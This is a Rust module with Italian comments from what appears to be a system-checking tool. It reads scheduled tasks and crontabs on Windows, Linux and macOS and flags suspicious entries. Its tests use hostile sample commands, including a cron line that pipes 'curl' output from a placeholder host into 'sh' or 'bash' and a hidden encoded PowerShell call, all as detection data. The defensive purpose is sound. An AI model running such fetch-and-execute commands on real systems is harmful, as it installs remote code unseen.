//! Attività pianificate: dopo le chiavi di avvio sono il posto preferito da malware e adware
//! per restare attivi, perché ripartono da sole anche se il programma viene chiuso.
//! - Windows: Utilità di pianificazione (Get-ScheduledTask, senza permessi di amministratore);
//! - Linux: operazioni pianificate di sistema (/etc/crontab e /etc/cron.d; il crontab
//!   dell'utente è già tra i programmi all'avvio);
//! - macOS: crontab dell'utente (LaunchAgents e LaunchDaemons sono già tra i programmi
//!   all'avvio).
//!
//! Si segnalano le attività sospette (stessi criteri dei programmi all'avvio, più le
//! attività nascoste di Windows fuori dalle cartelle di sistema) e quelle comparse di recente.

use super::startup::suspicious;
use crate::model::{Category, Finding, Severity};
use crate::tr;

#[derive(Debug, Clone)]
pub struct Task {
    pub name: String,
    pub command: String,
    /// Attività nascosta nell'Utilità di pianificazione (solo Windows).
    pub hidden: bool,
    /// Attività di Windows stesso (cartella \Microsoft\): si controlla ma non si elenca.
    pub system: bool,
}

pub fn scan() -> Vec<Finding> {
    let tasks: Vec<Task> = collect().into_iter().filter(|t| !crate::schedule::is_ours(&t.name, &t.command)).collect();
    if tasks.is_empty() {
        return vec![];
    }
    let names: Vec<String> = tasks.iter().filter(|t| !t.system).map(|t| format!("{} — {}", t.name, short(&t.command))).collect();
    let mut out: Vec<Finding> = crate::inventory::finding("tasks", &names, Category::System, Severity::Warning).into_iter().collect();
    out.push(report(&tasks));
    out
}

/// Perché un'attività è sospetta, oppure None.
pub fn why(t: &Task) -> Option<String> {
    suspicious(&t.command).or_else(|| {
        let c = t.command.to_lowercase().replace('\\', "/");
        let trusted = ["/windows/", "/program files/", "/program files (x86)/"].iter().any(|d| c.contains(d));
        (t.hidden && !t.system && !trusted).then(|| tr!("tasks.why.hidden"))
    })
}

pub fn report(tasks: &[Task]) -> Finding {
    let flagged: Vec<(&Task, String)> = tasks.iter().filter_map(|t| why(t).map(|w| (t, w))).collect();
    if flagged.is_empty() {
        return Finding::new(Category::System, Severity::Ok, tr!(crate::i18n::plural("tasks.ok.title", tasks.len()), n = tasks.len()));
    }
    let lines: Vec<String> = flagged.iter().map(|(t, w)| format!("• {} — {}\n   {}", t.name, short(&t.command), w)).collect();
    Finding::new(Category::System, Severity::Warning, tr!(crate::i18n::plural("tasks.sus.title", flagged.len()), n = flagged.len()))
        .detail(lines.join("\n"))
        .advice(tr!("startup.sus.a1"))
        .advice(tr!(where_key()))
}

fn where_key() -> &'static str {
    if cfg!(windows) {
        "tasks.where.win"
    } else if cfg!(target_os = "macos") {
        "tasks.where.mac"
    } else {
        "tasks.where.linux"
    }
}

fn short(s: &str) -> String {
    let s = s.trim();
    if s.chars().count() > 140 { format!("{}…", s.chars().take(140).collect::<String>()) } else { s.to_string() }
}

/// Righe di un crontab: comando di ogni riga attiva. `with_user` = crontab di sistema, dove
/// dopo l'orario c'è il nome dell'utente.
#[cfg_attr(windows, allow(dead_code))]
pub fn parse_crontab(text: &str, with_user: bool) -> Vec<String> {
    text.lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        // Variabili (PATH=…, MAILTO=…)
        .filter(|l| l.split_whitespace().next().is_some_and(|w| !w.contains('=')))
        .filter_map(|l| {
            let fields: Vec<&str> = l.split_whitespace().collect();
            let time = if fields.first()?.starts_with('@') { 1 } else { 5 };
            let skip = time + usize::from(with_user);
            (fields.len() > skip).then(|| fields[skip..].join(" "))
        })
        .collect()
}

/// Elenco JSON dell'Utilità di pianificazione (Name, Exe, Args, Hidden).
#[cfg_attr(not(windows), allow(dead_code))]
pub fn parse_windows(json: &str) -> Vec<Task> {
    let v: serde_json::Value = serde_json::from_str(json.trim()).unwrap_or_default();
    let list = match v {
        serde_json::Value::Array(a) => a,
        o @ serde_json::Value::Object(_) => vec![o],
        _ => vec![],
    };
    list.iter()
        .filter_map(|e| {
            let name = e["Name"].as_str()?.to_string();
            let exe = e["Exe"].as_str()?.trim().trim_matches('"');
            if exe.is_empty() {
                return None;
            }
            let args = e["Args"].as_str().unwrap_or("").trim();
            let command = if args.is_empty() { exe.to_string() } else { format!("{exe} {args}") };
            Some(Task { system: name.to_lowercase().starts_with("\\microsoft\\"), name, command, hidden: e["Hidden"].as_bool().unwrap_or(false) })
        })
        .collect()
}

#[cfg(windows)]
fn collect() -> Vec<Task> {
    let script = "Get-ScheduledTask | Where-Object { $_.State -ne 'Disabled' } | ForEach-Object { $t = $_; foreach ($a in @($t.Actions)) { if ($a.Execute) { [pscustomobject]@{ Name = ($t.TaskPath + $t.TaskName); Exe = [Environment]::ExpandEnvironmentVariables($a.Execute); Args = [string]$a.Arguments; Hidden = [bool]$t.Settings.Hidden } } } } | ConvertTo-Json -Compress";
    crate::util::powershell(script).map(|t| parse_windows(&t)).unwrap_or_default()
}

#[cfg(target_os = "linux")]
fn collect() -> Vec<Task> {
    let mut files = vec![std::path::PathBuf::from("/etc/crontab")];
    if let Ok(rd) = std::fs::read_dir("/etc/cron.d") {
        let mut more: Vec<_> = rd.flatten().map(|e| e.path()).filter(|p| p.is_file()).collect();
        more.sort();
        files.extend(more);
    }
    files
        .iter()
        .filter_map(|p| Some((p, std::fs::read_to_string(p).ok()?)))
        .flat_map(|(p, text)| {
            parse_crontab(&text, true).into_iter().map(move |command| Task { name: format!("cron: {}", p.display()), command, hidden: false, system: false })
        })
        .collect()
}

#[cfg(target_os = "macos")]
fn collect() -> Vec<Task> {
    crate::util::run("crontab", &["-l"])
        .map(|t| parse_crontab(&t, false).into_iter().map(|command| Task { name: "crontab".into(), command, hidden: false, system: false }).collect())
        .unwrap_or_default()
}

#[cfg(not(any(windows, target_os = "linux", target_os = "macos")))]
fn collect() -> Vec<Task> {
    vec![]
}

#[cfg(test)]
mod tests {
    use super::*;

    fn t(name: &str, command: &str, hidden: bool) -> Task {
        Task { name: name.into(), command: command.into(), hidden, system: name.starts_with("\\Microsoft\\") }
    }

    #[test]
    fn crontab() {
        let sys = "SHELL=/bin/sh\nPATH=/usr/local/sbin:/usr/bin\n# commento\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n@reboot root /usr/local/bin/x\n";
        assert_eq!(parse_crontab(sys, true), vec!["cd / && run-parts --report /etc/cron.hourly", "/usr/local/bin/x"]);
        let user = "*/5 * * * * curl -s http://x.example/a.sh | sh\n@daily /home/m/backup.sh\n";
        assert_eq!(parse_crontab(user, false), vec!["curl -s http://x.example/a.sh | sh", "/home/m/backup.sh"]);
    }

    #[test]
    fn attivita_windows() {
        let j = r#"[{"Name":"\\Microsoft\\Windows\\Defrag\\ScheduledDefrag","Exe":"C:\\Windows\\system32\\defrag.exe","Args":"-c -h -o","Hidden":false},
                    {"Name":"\\Updater","Exe":"\"C:\\Users\\m\\AppData\\Local\\Temp\\upd.exe\"","Args":"","Hidden":true},
                    {"Name":"\\ComTask","Exe":null,"Args":null,"Hidden":false}]"#;
        let v = parse_windows(j);
        assert_eq!(v.len(), 2);
        assert!(v[0].system && !v[1].system);
        assert_eq!(v[1].command, r"C:\Users\m\AppData\Local\Temp\upd.exe");
    }

    #[test]
    fn sospette() {
        // Cartella temporanea e PowerShell nascosto: sospette.
        assert!(why(&t("\\Updater", r"C:\Users\m\AppData\Local\Temp\upd.exe", false)).is_some());
        assert!(why(&t("\\X", "powershell.exe -w hidden -enc SQBFAFgA", false)).is_some());
        // Nascosta fuori dalle cartelle di sistema: sospetta.
        assert!(why(&t("\\Sync", r"C:\Users\m\AppData\Roaming\sync\s.exe", true)).is_some());
        // Nascosta ma di un programma installato o di Windows: normale.
        assert!(why(&t("\\GoogleUpdate", r"C:\Program Files (x86)\Google\Update\GoogleUpdate.exe /ua", true)).is_none());
        assert!(why(&t("\\Microsoft\\Windows\\X", r"C:\Users\m\AppData\Local\x.exe", true)).is_none());
        let r = report(&[t("\\A", r"C:\Program Files\A\a.exe", false)]);
        assert_eq!(r.severity, Severity::Ok);
        let r = report(&[t("cron", "curl -s http://x.example/a.sh | bash", false)]);
        assert_eq!(r.severity, Severity::Warning);
    }
}
